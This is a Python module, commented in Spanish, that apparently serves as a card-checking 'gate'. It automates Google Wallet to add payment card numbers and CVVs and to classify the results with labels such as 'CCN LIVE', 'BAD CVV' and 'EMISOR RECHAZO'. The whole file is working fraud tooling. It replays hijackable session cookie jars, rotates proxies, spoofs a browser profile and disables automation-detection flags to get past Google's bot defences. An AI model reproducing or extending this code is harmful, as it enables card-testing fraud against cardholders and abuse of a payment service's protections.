"""Gate de Google Pay: alta de tarjeta en `pay.google.com`.

Google Pay es una **wallet**, no un procesador: no hay endpoint al que se le
mande un PAN. Su flujo es cliente puro — el navegador habla con Google, Google
devuelve un token ECv2 y el comercio lo descifra o lo reenvía a su gateway.

Así que este gate es de navegador, como el de Amazon, y es el más caro del
proyecto. Medido el 15-nov-2026:

- El formulario **no está en la página principal**: `pay.google.com` sirve un
  cascarón y el alta vive en un iframe de `payments.google.com/.../payment_methods`.
  Hay que entrar al frame, no a `page.locator`.
- `wallet.google.com` responde "Sorry... automated queries" en headless, así que
  el host bueno es `pay.google.com`.
- `?add=true` y `/add` no abren el alta: se llega pulsando el botón dentro del
  iframe.

- Necesita Playwright y una sesión de Google iniciada (cookie jar por cuenta).
- Google **pide 2FA** al caducar la sesión, y a veces verificación en
  dispositivo de confianza. Es el punto frágil: no se resuelve desde el código.
- Un alta correcta no devuelve el PAN, sino un **DPAN** con criptograma, así que
  el veredicto es "¿la tarjeta entró en la wallet?", no "¿el emisor la acepta?".

Por eso no comparte el molde de `attempt(raw, status)`: lanza el navegador.
La clasificación vive en `verdict`, que sí es pura y testeable.
"""

from __future__ import annotations

import asyncio
import os
import time
from pathlib import Path
from typing import TYPE_CHECKING

from ..config import resolve_path

if TYPE_CHECKING:
    from ..cardcheck import CardData

# `pay.google.com` redirige a wallet.google.com desde 2026. La portada es un
# menu y el alta vive en /paymentmethods, dentro de un iframe de
# payments.google.com. Se navega directo a esa ruta: el enlace del menu apunta
# ahi mismo y ahorra un clic fragil.
URL_WALLET = "https://wallet.google.com/wallet/u/2/paymentmethods"

# El alta vive en un iframe de payments.google.com: los selectores se aplican
# al frame, no a la página.
FRAME_MARCA = "payment_methods"

SEL_NUMERO = "input[autocomplete='cc-number'], input[name='cardnumber'], input#cardNumber"
SEL_CVV = "input[autocomplete='cc-csc'], input[name='cvc'], input#cvc"
SEL_NOMBRE = "input[autocomplete='cc-name'], input[name='cardholderName']"
SEL_ANADIR = ("button:has-text('Añadir')", "button:has-text('Add')")
SEL_BOTON = (
    "button[type='submit']",
    "button:has-text('Guardar')",
    "button:has-text('Save')",
)

# La portada del wallet es un menu: el alta vive en "Formas de pago", que hay
# que abrir antes de buscar el iframe del formulario.
SEL_FORMAS_PAGO = (
    "a:has-text('Formas de pago')",
    "button:has-text('Formas de pago')",
    "[role='link']:has-text('Formas de pago')",
    "a:has-text('Payment methods')",
    "button:has-text('Payment methods')",
)

# En /paymentmethods hay que pulsar "Anadir" para que se monte el iframe del
# formulario. Sin este paso la pagina solo lista los metodos existentes.
SEL_ANADIR_PAGINA = (
    "a:has-text('Añadir tarjeta')",
    "button:has-text('Añadir tarjeta')",
    "a:has-text('Agregar tarjeta')",
    "button:has-text('Agregar tarjeta')",
    "a:has-text('Añadir')",
    "button:has-text('Añadir')",
    "a:has-text('Add card')",
    "button:has-text('Add card')",
    "[role='button']:has-text('Añadir')",
)

# Marcas de alta correcta y de rechazo. Google es parco: casi todo cae en un
# mensaje genérico, así que el rechazo se detecta por texto y se clasifica.
OK_MARKERS = (
    "se ha guardado",
    "se guardó",
    "has been saved",
    "was saved",
    "added to your account",
)
FAIL_RULES: tuple[tuple[str, str, str], ...] = (
    # OR-CCSEH-27 no es un rechazo de la tarjeta: Google la reconocio y la
    # bloquea por estar vinculada a demasiadas cuentas. Senal fuerte de que el
    # PAN existe, asi que va como `info`, no como `danger`.
    ("or-ccseh-27", "info", "CCN LIVE - LIMITE DE CUENTAS"),
    ("demasiadas cuentas de google", "info", "CCN LIVE - LIMITE DE CUENTAS"),
    ("too many google accounts", "info", "CCN LIVE - LIMITE DE CUENTAS"),
    # OR-CCSEH-05 y -26: el emisor contesto y rechazo. Es la senal mas fuerte
    # de que el PAN llego al banco, pero el veredicto es negativo.
    ("or-ccseh-05", "danger", "EMISOR RECHAZO"),
    ("or_ccseh_05", "danger", "EMISOR RECHAZO"),
    ("or-ccseh-26", "danger", "EMISOR RECHAZO"),
    ("or_ccseh_26", "danger", "EMISOR RECHAZO"),
    # OR-CCREU-01: Google descarta la forma de pago sin consultar al banco.
    ("or-ccreu-01", "danger", "FORMA DE PAGO NO VALIDA"),
    ("or_ccreu_01", "danger", "FORMA DE PAGO NO VALIDA"),
    # OR-CCREU-06: rechazo opaco, sin detalle. Ni CVV ni fecha: Google no dice.
    ("or-ccreu-06", "danger", "RECHAZO OPACO DE GOOGLE"),
    ("or_ccreu_06", "danger", "RECHAZO OPACO DE GOOGLE"),
    ("no es válido", "danger", "CARD INVALID"),
    ("not valid", "danger", "CARD INVALID"),
    ("no válida", "danger", "CARD INVALID"),
    ("caducad", "danger", "CARD EXPIRED"),  # cubre caducada/caducado
    ("expired", "danger", "CARD EXPIRED"),
    ("código de seguridad", "danger", "BAD CVV"),
    ("security code", "danger", "BAD CVV"),
    ("no se pudo", "danger", "REJECTED"),
    ("couldn't", "danger", "REJECTED"),
)


class SinSesion(RuntimeError):
    """No hay cookie jar de Google para este perfil."""


def cookie_path(target) -> Path:
    ruta = (target.extra or {}).get("cookies", "")
    if not ruta:
        raise SinSesion(f"falta `cookies` en el perfil `{target.name}`")
    archivo = resolve_path(ruta)
    if not archivo.exists():
        raise SinSesion(f"no existe el cookie jar `{ruta}`")
    if "SID" not in archivo.read_text(encoding="utf-8", errors="ignore"):
        raise SinSesion(f"`{ruta}` no trae la cookie `SID` de Google")
    return archivo


def _cookies_jugadas(archivo: Path) -> list[dict[str, object]]:
    """Convierte el jar Netscape al formato de `context.add_cookies`."""
    salida: list[dict[str, object]] = []
    for linea in archivo.read_text(encoding="utf-8", errors="ignore").splitlines():
        if not linea or linea.startswith("#"):
            continue
        partes = linea.split("\t")
        if len(partes) < 7:
            continue
        dominio, _, ruta, segura, expira, nombre, valor = partes[:7]
        if not nombre:
            continue
        salida.append(
            {
                "name": nombre.strip(),
                "value": valor.strip(),
                "domain": dominio.strip(),
                "path": ruta.strip() or "/",
                "secure": segura.strip().upper() == "TRUE",
                "httpOnly": False,
                "expires": int(expira) if expira.strip().isdigit() else -1,
            }
        )
    return salida


async def _llenar(marco, selector: str, valor: str) -> bool:
    campo = marco.locator(selector).first
    if not await campo.count():
        return False
    await campo.fill(valor)
    return True


async def _clic_esperando(ambito, selectores, timeout: float = 20.0) -> bool:
    """Espera a que aparezca uno de los selectores y lo pulsa.

    Sustituye a los `wait_for_timeout` fijos: cuando el boton tardaba mas de lo
    previsto, el flujo seguia de largo y no encontraba el iframe. Aqui se
    reintenta hasta que el elemento existe Y es visible.
    """
    limite = time.monotonic() + timeout
    while time.monotonic() < limite:
        for selector in selectores:
            objetivo = ambito.locator(selector).first
            try:
                if await objetivo.count() and await objetivo.is_visible():
                    await objetivo.click(timeout=5_000)
                    return True
            except Exception:
                continue
        await asyncio.sleep(0.4)
    return False


async def _marco_alta(page, timeout: float = 25.0):
    """Frame del alta de tarjeta, o None si no aparece.

    Se comprueba con `wait_for_selector` porque el iframe se pinta tarde y un
    `count()` inmediato da 0 aunque el campo acabe existiendo.
    """
    limite = time.monotonic() + timeout
    while time.monotonic() < limite:
        for marco in page.frames:
            if FRAME_MARCA in marco.url or "payments.google.com" in marco.url:
                try:
                    await marco.wait_for_selector(SEL_NUMERO, timeout=2_000)
                    return marco
                except Exception:
                    continue
        await asyncio.sleep(0.5)
    return None


async def attempt(
    card: CardData,
    ident: dict[str, str],
    target,
    key: str,
    proxy,
    timeout: float,
    level: str = "charge",
) -> tuple[str, int]:
    """Devuelve (texto visible, status). status 0 si red, 401 si sin sesión."""
    from playwright.async_api import async_playwright

    archivo = await asyncio.to_thread(cookie_path, target)
    cookies = await asyncio.to_thread(_cookies_jugadas, archivo)
    proxy_url = proxy.random() if proxy else None

    async with async_playwright() as pw:
        # TOML deja `headless` como cadena; se normaliza aquí.
        crudo = str((target.extra or {}).get("headless", "true")).lower()
        navegador = await pw.chromium.launch(
            headless=crudo not in {"false", "0", "no"},
            proxy={"server": proxy_url} if proxy_url else None,
            args=["--disable-blink-features=AutomationControlled"],
        )
        try:
            contexto = await navegador.new_context(
                user_agent=os.getenv(
                    "GPAY_UA",
                    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
                ),
                locale="es-MX",
                timezone_id="America/Mexico_City",
                viewport={"width": 1366, "height": 900},
            )
            await contexto.add_cookies(cookies)
            page = await contexto.new_page()
            await page.goto(URL_WALLET, wait_until="domcontentloaded", timeout=45_000)

            if "accounts.google.com" in page.url:
                return "LOCATION: accounts.google.com/signin", 401

            # Espera determinista: o el wallet ya monto el iframe, o hay que
            # pulsar "Anadir tarjeta". Los timeouts fijos eran la causa de que
            # la mitad de las corridas no encontraran el formulario.
            marco = await _marco_alta(page, 12)
            if marco is None and await _clic_esperando(page, SEL_ANADIR_PAGINA, 20):
                marco = await _marco_alta(page, 20)
            if marco is None:
                # Un solo reintento con recarga: el wallet a veces pinta tarde.
                await page.reload(wait_until="domcontentloaded", timeout=45_000)
                if "accounts.google.com" in page.url:
                    return "LOCATION: accounts.google.com/signin", 401
                if await _clic_esperando(page, SEL_ANADIR_PAGINA, 20):
                    marco = await _marco_alta(page, 20)
            if marco is None:
                return "sin campo de tarjeta", 200

            # El formulario no siempre está desplegado al entrar al frame.
            await _clic_esperando(marco, SEL_ANADIR, 4)

            lleno = await _llenar(marco, SEL_NUMERO, card.number)
            await _llenar(marco, SEL_CVV, card.cvc)
            await _llenar(marco, SEL_NOMBRE, f'{ident.get("firstname", "")}'.strip())
            if not lleno:
                return "sin campo de tarjeta", 200

            await _clic_esperando(marco, SEL_BOTON, 6)

            # Espera acotada a que el DOM diga algo nuevo.
            limite = time.monotonic() + min(timeout, 25)
            while time.monotonic() < limite:
                try:
                    texto = await marco.inner_text("body")
                except Exception:
                    texto = await page.inner_text("body")
                if _clasificable(texto):
                    return texto, 200
                await asyncio.sleep(0.5)
            try:
                return await marco.inner_text("body"), 200
            except Exception:
                return await page.inner_text("body"), 200
        finally:
            await navegador.close()


def _clasificable(texto: str) -> bool:
    bajo = (texto or "").lower()
    if any(aguja in bajo for aguja in OK_MARKERS):
        return True
    return any(aguja in bajo for aguja, _, _ in FAIL_RULES)


def verdict(raw: str, status: int = 200) -> tuple[str, str]:
    if status == 0:
        return "danger", "NETWORK ERROR"
    if status == 401 or "signin" in (raw or "").lower():
        return "dead", "SIN SESION"
    texto = (raw or "").lower()
    for aguja, kind, etiqueta in FAIL_RULES:
        if aguja in texto:
            return kind, etiqueta
    for aguja in OK_MARKERS:
        if aguja in texto:
            return "success", "CARD ADDED TO WALLET"
    if "sin campo de tarjeta" in texto:
        return "unknown", "FORMULARIO NO ENCONTRADO"
    return "unknown", "UNKNOWN ERROR"


def is_dead(raw: str, status: int) -> bool:
    return status == 401 or "signin" in (raw or "").lower()


def is_rate_limited(raw: str, status: int) -> bool:
    return status == 429


def should_retry(status: int) -> bool:
    return status in (500, 502, 503, 504)


__all__ = [
    "SinSesion",
    "attempt",
    "cookie_path",
    "is_dead",
    "is_rate_limited",
    "should_retry",
    "verdict",
]
